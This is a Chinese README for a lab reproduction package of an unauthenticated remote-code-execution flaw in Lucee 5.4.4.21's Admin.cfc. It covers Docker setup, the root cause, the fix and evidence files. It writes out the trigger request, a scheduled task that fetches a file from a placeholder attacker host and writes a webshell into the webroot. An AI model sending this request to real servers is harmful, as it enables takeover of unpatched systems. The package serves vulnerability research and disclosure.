# lucee_5.4.4.21 —— CVE-2026-157914 复现交付包

Lucee 5.4.4.21（< 5.4.4.22）`/lucee/Admin.cfc` 的 remote 方法 `invoke()` 缺失认证：
未认证请求可在口令校验之前触达 `<cfadmin action="schedule">`，用计划任务（`publish=true`）把
攻击者 URL 的响应写入 webroot（`/var/www/<name>.cfm`），再请求该 .cfm 即可执行 CFML → 未认证 RCE。

- 种子：`CVE-2026-157914`（CWE-306，CVSS 9.8）
- 镜像：`lucee:5.4.4.21`，digest `sha256:7321504b8b406b35d57f4832859533949dcb0f40e06c926f94c67548ed064dfc`（role=repro）
- 交付内容：`MANIFEST.json`（契约）、本 README、复现报告、`poc/`、`evidence/`（PCAP + SHA256SUMS + MAP.tsv）、`docs/`（扩展候选）、顶层镜像 tar

## 快速开始（一键起环境并复现）

```bash
# 1) 载入交付镜像 tar（顶层唯一的 .tar 文件）
docker load -i ./*.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':[0-9.]+$' | grep -i lucee | head -1)
echo "$IMG"    # 应为 lucee:5.4.4.21

# 2) 起容器（宿主随机端口映射容器 8888；仅监听 127.0.0.1）
docker run -d --name lucee-repro -p 127.0.0.1::8888 "$IMG"
PORT=$(docker port lucee-repro 8888/tcp | awk -F: '{print $2}' | head -1)
echo "http://127.0.0.1:$PORT/lucee/admin/web.cfm"

# 3) 未认证 PoC（自带抓包一体验证；也可 run 第 5 步的脚本）
REPRO_NONCE=DEMO-$(date +%s) python3 poc/cve-2026-157914.py --target "http://127.0.0.1:$PORT"

# 4) 清理
docker rm -f lucee-repro
```

> 注意：容器里跑的是真实 Lucee 实例，**不要**把容器端口暴露到公网/不可信网络；镜像仅用于漏洞复现研究。

## 镜像说明

- 基于官方镜像 `lucee/lucee:5.4.4.21-SNAPSHOT`（受影响版本，上游已不再维护该 tag 的修复线）
- 唯一改动：在 `/opt/lucee/web/lucee-web.xml.cfm` 根元素写入 web 管理员口令哈希 `hspw`
  （口令 `LuceePass2026!`，`hspw = sha256^5(hex) of "password:<salt>"`）——让实例从启动起就处于
  “已设置管理员口令”的受保护状态；**未改任何 Lucee 代码**。该口令不需要被攻击者知道，攻击不依赖它。
- 容器端口 **8888**（官方 5.4 镜像 Tomcat 的 port，image 的 EXPOSE 8080 是历史遗留，不要用）。

## 目录

| 路径 | 内容 |
|---|---|
| `MANIFEST.json` | 交付契约（镜像 digest、每条 CVE 的 verdict/证据/pcap/nonce/verified_at/verified_on） |
| `README.md` | 本文件（含 STATUS 状态块） |
| `REPORT-CVE-2026-157914.md` | 种子漏洞复现报告（PASS） |
| `poc/cve-2026-157914.py` | 种子 PoC（未认证 invoke → schedule update+run → webshell） |
| `evidence/CVE-2026-157914.pcap` | 种子 PASS 的抓包（69 帧） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验与抓包溯源 |
| `docs/CVE-2026-157914-nvd-candidates.md` | NVD + CVE.org 关键词扩展候选表（`lucee`） |

## 复现要点（详见报告）

1. 对照：实例已设口令，错误口令调用需口令的 admin 动作 `getmappings` → `HTTP 500 read access is protected`
2. 触发：未认证 `POST /lucee/Admin.cfc`（`method=invoke`，`argumentCollectionFormat=json`，
   `attributeCollection={"action":"schedule","scheduleAction":"update","operation":"httprequest",
   "task":...,"url":"http://<attacker>/payload.cfm","interval":"daily","startdate":"2026-12-23",
   "starttime":"00:00:01","publish":true,"path":"/var/www","file":"rce_<nonce>.cfm"}`
   → 再 `scheduleAction=run`
3. 请求 `/rce_<nonce>.cfm` → `WEBSHELL-<nonce> uid=0(root)...`

漏洞根因：`Admin.java` 的 `_doStartTag()` 在口令校验（`// Password` 段）**之前**就
`if (action.equals("schedule")) { doTagSchedule(); return; }`，`schedule` 分支不看 `password`；
`Admin.cfc invoke()` 的 `password` 只是 `Decrypt(arguments.password, sec)`，任意合法 UUEncode 串都能过。
修复（5.4.4.22）：`invoke()` 里先 `<cfadmin action="connect">` 强制口令校验。

## STATUS

见文末「复现状态（自动生成）」区块（由 `status.sh --write-readme` 维护）。

## 已知不足 / 边界

- 仅在 5.4 线 5.4.4.21 验证；6.0 线（< 6.0.1.1）按源码同构推断、未另建环境。
- 修复版（5.4.4.38，>= 5.4.4.22）的实测对照**未执行**：该镜像拉取 900s 超时未完成（见 `REPORT-CVE-2026-157914.md` §6/§7，修复依据为源码 diff）。
- 触发瞬间 Lucee 偶发 500 NPE（`Admin.java:462 adminSync.broadcast` 在 finally，属 tag 池/调用顺序问题），
  不影响任务创建与文件落盘。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-157914 | PASS | 69 | evidence/CVE-2026-157914.pcap | poc/cve-2026-157914.py | REPORT-CVE-2026-157914.md | 未认证 Admin.cfc invoke（错误口令）调用 cfadmin schedule：update+run 使 Lucee 抓取攻击者 URL 并写入 /var/www/rce_RV-89d8e0247b4d41381ca5b061.cfm，请求该 .cfm 返回 WEBSHELL-RV-89d8e0247b4d41381ca5b061 与 uid=0(root)；对照 getmappings 错误口令被拒 HTTP 500 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
